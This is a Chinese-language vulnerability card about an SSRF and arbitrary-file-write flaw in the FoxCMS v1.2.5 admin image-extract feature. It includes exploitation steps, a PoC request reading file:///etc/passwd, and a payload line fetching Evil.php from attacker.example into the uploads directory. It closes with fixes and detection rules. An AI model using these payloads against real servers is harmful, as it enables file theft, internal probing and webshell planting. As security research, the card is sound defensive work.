---
id: web-generic-ssrf-image-extract-curl-file-scheme-file-write-persist
title: 后台"网络提取"图片 SSRF：curl 未限制协议读 file:// 任意文件，抓取内容按 URL basename 落盘 uploads，后缀校验失败跳过 unlink 使文件永久留存（可植入 .php）
type: scenario
domain: web
path: web/generic/ssrf
technique: image-extract-curl-ssrf-file-write-persist
tags:
- php
- ssrf
- curl
- file-scheme
- arbitrary-file-read
- file-write
- cms
- admin
- upload
cve: []
severity: high
confidence: high
affected_versions: v1.2.5
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1075
  verified_at: '2026-12-11T19:55:33+08:00'
  notes: 已对照原文与17张图片核对；调用链（picManager type=extract→getImg→ImageUtil::download→get_url_content curl→file_put_contents uploads/日期/basename）、后缀白名单失败跳过unlink、file:///etc/passwd落盘回读与内网php -S SSRF均一致；affected_versions v1.2.5原文明确标注；uploads下PHP执行原文未验证，卡片已如实说明
url: /docs/web/generic/ssrf/web-generic-ssrf-image-extract-curl-file-scheme-file-write-persist/
draft: false
kb_aliases:
- 网络提取图片 SSRF
- extractUrl file://
- get_url_content curl
- ImageUtil download 任意文件写入
- 后缀校验失败跳过 unlink
- uploads 任意文件写入
---

## 一句话结论

后台"网络提取图片"功能把用户传入的 `extractUrl` 交给 `curl` 抓取且未限制协议，可用 `file://` 读取服务器任意文件、用 `http://内网` 探测内网服务；抓到的内容会以 URL 的 basename 为文件名写入 `uploads/<日期>/` 目录，随后图片后缀/类型校验失败返回 code=0 时上层跳过 `unlink`，导致文件永久留在 Web 可访问目录——攻击者可借此把自控 URL 返回的任意内容（包括 `.php` 文件）写入可预测路径，是否进一步执行取决于 uploads 目录是否解析 PHP。

## 原理

- **调用链**：图片管理器控制器 `picManager()` 在 `event=change&handle=get&type=extract` 时取 `$url = $param["extractUrl"]` 传给 `getImg($url)`；`getImg` 调用 `ImageUtil::download($url, $filename)` 下载，成功后 `new File($fileName)` 交给 `ImageUtil::upload($file)`；`upload` 只在返回 `code==1`（上传成功）时才执行 `unlink($fileName)`。
- **curl 无协议/目标限制**：`download` 内部经 `get_url_content($url)` 执行 `curl_init/curl_setopt(CURLOPT_URL)/curl_exec`，未设置 `CURLOPT_PROTOCOLS`、未做主机白名单，libcurl 默认支持 `file://` 等协议，因此 `file:///etc/passwd` 直接读取本地文件，`http://127.0.0.1:port/` 可请求内网服务。
- **文件名可控**：`filename = basename($url)`，攻击者可通过 URL 的路径段决定落盘文件名（如 `.../shell.php` 得到 `shell.php`），无任何过滤。
- **落盘路径可预测**：写文件路径为 `config('filesystem.disks.folder') . DIRECTORY_SEPARATOR . date("Ymd")`，默认即 `uploads/<年月日>/`，位于 Web 根下可直接访问。
- **unlink 跳过是留存关键**：抓取完成后 `upload` 按后缀白名单校验（bmp/jpg/jpeg/gif/svg/ico/png 等）；`passwd`、`php` 等后缀不在白名单时返回 `code=0`，`getImg` 的 `unlink` 分支不会命中，文件继续留在 uploads 目录——先写后验、失败不清理，形成任意内容写入 Web 目录的原语。原文实测 `file:///etc/passwd` 后可通过 `/uploads/20250125/passwd` 读回文件内容。
- **与"写后删"竞争类的区别**：不需要抢删除窗口；校验失败直接跳过删除，文件名由攻击者决定且路径可预测，落盘即持久，因此可直接当作"服务端取回内容 → 写 Web 目录"的文件落地通道使用。若 uploads 目录被 Web 服务器配置为解析 PHP，写入 `.php` 内容即可 getshell；该步取决于目标服务器配置，原文未验证执行。
- **认证前提**：`PicManager` 属于后台控制器，需要管理员会话；但管理员会话可经弱口令/后台泄露等前置获得，漏洞本质是后台功能未做输入约束。

## 触发条件

- 目标为使用该图片管理实现的 FoxCMS v1.2.5（原文标注受影响版本）或同类代码。
- 攻击者持有后台管理员会话，图片管理器"网络提取"功能可用。
- PHP 启用 curl 扩展，且未限制 `file://` 等协议（默认 libcurl 支持）。
- Web 根下 uploads 目录可写、可通过 HTTP 访问；若服务器解析 uploads 下 PHP，可进一步代码执行。
- 服务器可访问攻击者托管 URL（写入自定义内容）或目标内网（SSRF 探测）。

## 利用步骤

1. 登录后台，进入任意可"添加图片"的内容编辑处（如公司简介），切换到"网络提取"。
2. 抓取请求，确认参数形如 `event=change&handle=get&type=extract&extractUrl=<url>&isStamped=0`。
3. 内网探测：把 `extractUrl` 设为 `http://127.0.0.1:<port>/<path>`，观察响应与目标服务访问日志，确认 SSRF 成立。
4. 任意文件读取：设 `extractUrl=file:///etc/passwd`（Windows 用 `file:///C:/Windows/win.ini`），然后访问 `http://target/uploads/<YYYYMMDD>/passwd` 读回内容（文件名取 URL basename）。
5. 任意内容写入：在攻击者 HTTP 服务上托管内容文件（如 `Evil.php`），设 `extractUrl=http://attacker/Evil.php`，文件将落盘为 `uploads/<YYYYMMDD>/Evil.php`；因后缀校验失败不会删除。
6. 若目标 uploads 目录解析 PHP，访问该路径即执行；否则该原语仅是 Web 目录任意文件写入，可用于钓鱼页/覆盖已有资源等,需按环境评估。
7. 清理测试文件并记录证据。

## PoC

```http
POST /index.php/admin<随机>/PicManager/picManager.html HTTP/1.1
Host: target
Cookie: <admin-session>
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest

handle=get&type=extract&extractUrl=file:///etc/passwd&isStamped=0&event=change
```

随后访问：`http://target/uploads/20250125/passwd` 即回显 `/etc/passwd` 内容（原文实测）。

内网 SSRF 与 PHP 文件落地：

```text
extractUrl=http://127.0.0.1:8999/2.php        # 内网服务收到请求（原文以本地 php -S 验证）
extractUrl=http://attacker.example/Evil.php   # 内容写入 uploads/<日期>/Evil.php，校验失败不删除
```

说明：原文验证了 file:// 读取与落盘回读；uploads 下 PHP 是否可执行未在原文中验证，本卡不宣称该环境的 RCE。

## 变体与关联

- 协议变体：`http/https` 探测内网、`file` 读本地文件；libcurl 支持时还可尝试 `dict/gopher`（取决于编译）。
- 文件名变体：basename 带扩展名决定落盘名；可用 `..%2f` 类编码测试是否影响路径，但按原文实现文件名不参与目录穿越。
- 留存变体：其它"先写临时文件再校验、失败不清理或清理不彻底"的下载/转存功能，均可形成写入 Web 目录的原语；与"写后删"型（需条件竞争回读）不同，本类直接持久。
- 关联：[[web-generic-ssrf-xinhu-downwxpic-picurl-file-read-race]]（curl file:// 读取后落盘 upload 目录，但类型校验失败会删除，需要竞争回读）、[[web-generic-ssrf-php-curl-get-file-scheme-config-read]]（PHP curl 未限制协议的纯回显型读取）、[[web-generic-ssrf-image-proxy-url-param-file-scheme-arbitrary-read]]（图片代理 file:// 读取回显）。
- 边界：需后台会话；curl 若禁用 file 协议或在代码/php.ini 限制 `CURLOPT_PROTOCOLS`，读取分支不成立；uploads 目录不可写或被 Web 服务器禁止访问时落盘原语失效；PHP 执行能力取决于服务器配置。

## 检测与防御

- 修复：对抓取 URL 做协议白名单（仅 http/https）并在解析后校验目标 IP，拒绝回环/内网/链路本地；禁用 `file/dict/gopher`。
- 修复：下载内容先校验真实图片类型，再写入 Web 目录之外；临时文件名随机化并显式清理；不要用 URL basename 作为落盘名。
- 加固：uploads 目录禁止脚本执行与目录浏览；后台功能加二次校验与审计；图片抓取服务独立低权限运行。
- 检测：请求中 `extractUrl` 出现 `file://`、内网 IP、回环地址；`uploads/<日期>/` 下出现非图片扩展名或内容为文本/脚本的文件；Web 进程访问本地敏感文件；对同一后台接口短时间多次抓取。
